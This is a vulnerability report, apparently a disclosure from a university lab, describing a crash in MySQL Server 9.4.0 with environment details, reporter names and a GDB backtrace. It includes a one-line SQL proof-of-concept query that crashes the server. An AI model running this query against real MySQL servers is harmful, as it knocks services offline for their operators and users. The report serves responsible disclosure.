Hi, I found a potential security bug recently in the latest release version of MySQL server which crashes the server. The detail is as follow.

Description:

MySQL server 9.4.0 crashes at Query_expression::optimize

Server Version:
MySQL Server 9.4.0 (docker)
docker.io/library/mysql:9.4.0
sha256:90a3b642725710b3a8093cd1bdd678f7c618aa38ea33afd4d5e5fca21c0b88b0

Reported by:
Jingzhou Fu in WingTecher Lab of Tsinghua University
Zhiyong Wu in WingTecher Lab of Tsinghua University
Jie Liang in WingTecher Lab of Tsinghua University and Beihang University (email: liangjie.mailbox.cn@gmail.com)
Qifan Liu in WingTecher Lab of Tsinghua University and Beihang University (email: imchifan@buaa.edu.cn)

OS version and name:
Ubuntu 20.04.2 LTS (Focal Fossa)
Linux 5.4.195-1-pve #1 SMP PVE 5.4.195-1 (Wed, 13 Jul 2022 13:19:46 +0200) x86_64 x86_64 x86_64 GNU/Linux

PoC:
SELECT (WITH x(x) AS (SELECT 1) SELECT x FROM x WHERE 'x' AND x IN (SELECT CONCAT_WS(LEAD(1.000000) OVER (), (SELECT x WHERE AVG((SELECT x FROM x))))));

GDB Trace:
```
#0  0x0000000000c63106 in Query_expression::optimize(THD*, TABLE*, bool) ()
#1  0x0000000000f10bf9 in Item_subselect::exec(THD*) ()
#2  0x0000000000ef1fc8 in Item_singlerow_subselect::val_decimal(my_decimal*) ()
#3  0x0000000000f36139 in Item_sum_sum::add() ()
#4  0x0000000000f362a3 in Item_sum_avg::add() ()
#5  0x00000000010b8fb4 in AggregateIterator::Read() ()
#6  0x0000000000c64000 in Query_expression::ExecuteIteratorQuery(THD*) ()
#7  0x0000000000c643aa in Query_expression::execute(THD*) ()
#8  0x0000000000bf5f53 in Sql_cmd_dml::execute_inner(THD*) ()
#9  0x0000000000bf475f in Sql_cmd_dml::execute(THD*) ()
#10 0x0000000000baf70a in mysql_execute_command(THD*, bool) ()
#11 0x0000000000bb32ef in dispatch_sql_command(THD*, Parser_state*, bool) ()
#12 0x0000000000bb541a in dispatch_command(THD*, COM_DATA const*, enum_server_command) ()
#13 0x0000000000bb61c9 in do_command(THD*) ()
#14 0x0000000000ced6ef in handle_connection ()
#15 0x0000000001df4532 in pfs_spawn_thread ()
#16 0x00007f5cf6f9c1aa in start_thread () from target:/lib64/libc.so.6
#17 0x00007f5cf70205b4 in clone () from target:/lib64/libc.so.6
```